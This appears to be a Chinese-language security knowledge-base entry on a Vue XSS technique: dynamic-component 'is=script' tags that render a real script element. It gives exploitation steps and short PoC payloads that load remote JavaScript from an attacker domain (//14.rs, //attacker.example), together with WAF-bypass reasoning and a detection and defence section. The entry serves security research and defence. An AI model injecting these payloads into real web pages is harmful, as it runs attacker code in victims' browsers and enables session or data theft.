---
id: web-generic-xss-vue-dynamic-component-is-script-src
title: Vue 动态组件 is 属性渲染 script 标签：<x is=script src=//...>（v2）与 <component is=script ...>（v3）从外部加载脚本执行
type: scenario
domain: web
path: web/generic/xss
technique: vue-dynamic-component-is-attribute-script-tag-xss
tags:
- vue
- xss
- script-gadget
- dynamic-component
- script-tag
- waf-bypass
- javascript
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V977
  verified_at: '2026-11-20T22:16:41+08:00'
  notes: 已对照原文核对；v2 <x is=script src=//14.rs> 23 字节、v3 <component is=script src=//⑭.₨> 31 字节、v3 text 属性内联、动态组件/teleport 向量在 CSP 下被拦截（取决于策略）均与原文一致；原文未声明 Vue 受影响版本区间故未设 affected_versions；在线 POC 为外链未验证。
url: /docs/web/generic/xss/web-generic-xss-vue-dynamic-component-is-script-src/
draft: false
kb_aliases:
- Vue 动态组件 XSS
- is=script
- component is=script
- _resolveDynamicComponent
- Vue script 标签注入
- Vue 最短 XSS 向量
- 23 字节 XSS
---

## 一句话结论

Vue 的动态组件 `is` 属性值可以是 HTML 标签名：Vue 2 中 `<x is=script src=//attacker>` 会把未知标签 x 替换成真实 `<script src=...>`，Vue 3 中 `<component is=script src=//⑭.₨>` 经 `_resolveDynamicComponent("script")` 渲染出脚本标签，浏览器随即从攻击者域加载并执行 JS；整个载荷 23～31 字节，且不包含 `<script` 字面量，可绕过只匹配脚本标签文本的过滤规则。

## 原理

- Vue 的动态组件语法用 `is` 属性决定实际渲染的组件或标签。Vue 2 对未知自定义标签（如 `<x>`）配合 `is=script` 会按 `is` 的值替换为原生标签；Vue 3 的 `_resolveDynamicComponent` 在内建标签名（字符串）时返回该标签，`_createBlock` 生成对应元素并把其余属性作为 attrs 设置。
- 生成的元素就是真实的 `<script>`，其 `src` 指向攻击者控制的 URL；浏览器把脚本元素插入文档时按 script-src 策略加载并执行外部脚本。
- 因为模板里只出现 `is=script` 与 `src`，不出现 `<script`、`onerror` 等常见特征串，HTML 过滤器/黑名单若仅拦关键字会被绕过；动态组件属性是框架的正常功能，白名单过滤器通常不会禁用。
- Vue 3 还可以 `<component is=script text=alert(1)>`：DOM 属性 form 的 `text` 会作为文本节点内容放入 script 标签并进入 DOM，从而执行内联代码（是否受 CSP 限制取决于策略）。
- 与表达式 gadget 的区别：本技巧不需要表达式求值（不需要 `unsafe-eval` 之外的 Function 路径），但需要浏览器允许加载脚本；文章指出动态组件与 teleport 类向量在 CSP 下会被拦截（取决于具体策略），而表达式类 gadget 在放开 unsafe-eval 时可用。

## 触发条件

- 用户输入可控地进入 Vue 模板的标签/属性上下文（模板注入），站点使用 Vue runtime compiler。
- 过滤器允许动态组件语法（`is` 属性）但试图拦截 `<script`/事件处理器字面量。
- 浏览器允许加载外部脚本：无 CSP，或 CSP 的 script-src 允许攻击者域/相对协议 URL；严格 CSP 下改用模板表达式 gadget。

## 利用步骤

1. 确认 Vue 版本：v2 用任意未知标签名 + `is=script`；v3 用内建 `<component>` 标签。
2. 在攻击者服务器放置要执行的 JS。
3. 注入 `<x is=script src=//attacker.example>`（v2，23 字节）或 `<component is=script src=//⑭.₨>`（v3，31 字节，其中 ⑭.₨ 是 14.rs 的 Unicode 同形缩写技巧，也可直接用域名）。
4. 页面渲染出 `<script src=...>`，脚本加载执行。
5. v3 可改用 `<component is=script text=alert(1)>` 走内联文本；若被 CSP 拦截则回退到表达式 gadget（`_c.constructor`/`_Vue.h.constructor`）。

## PoC

```html
<!-- Vue 2（23 字节） -->
<x is=script src=//14.rs>

<!-- Vue 3（31 字节） -->
<component is=script src=//⑭.₨>

<!-- Vue 3：DOM 属性文本进入 script -->
<component is=script text=alert(1)>
```

说明：原始研究用 `//14.rs` 作为最短域名示例；实际测试替换为攻击者控制域。

## 变体与关联

- 同类「不写表达式生成脚本标签」的思路在 AngularJS 中体现为 `ng-include` 的 src 表达式，可参见 [[web-generic-xss-angularjs-ng-include-src-expression]]。
- 表达式 gadget 见 [[web-generic-xss-vue-template-expression-scope-function-constructor]]；Vue 3 的 `<teleport to=script>` 也能把文本移入脚本标签，见 [[web-generic-xss-vue-teleport-text-to-script-style]]。
- 若页面已有 Vue 的 mXSS 突变面，可把本向量作为突变后的执行载荷，见 [[web-generic-xss-vue-attribute-quote-svg-noscript-mxss]]。

## 检测与防御

- 不把用户输入当模板；生产使用 runtime-only 构建；过滤器需要同时处理动态组件语法，而不是只黑名单 `<script`。
- 使用严格 CSP（禁止外部未知脚本域、禁止 inline），可阻断本向量的脚本加载，但无法阻断放开 unsafe-eval 时的表达式 gadget，需框架层修复。
- 检测：模板/存储内容中出现 `is=script`、`is="script"`、`<component ... is=`、`_resolveDynamicComponent` 等模式；同时监控页面向非常规域发起的脚本加载。
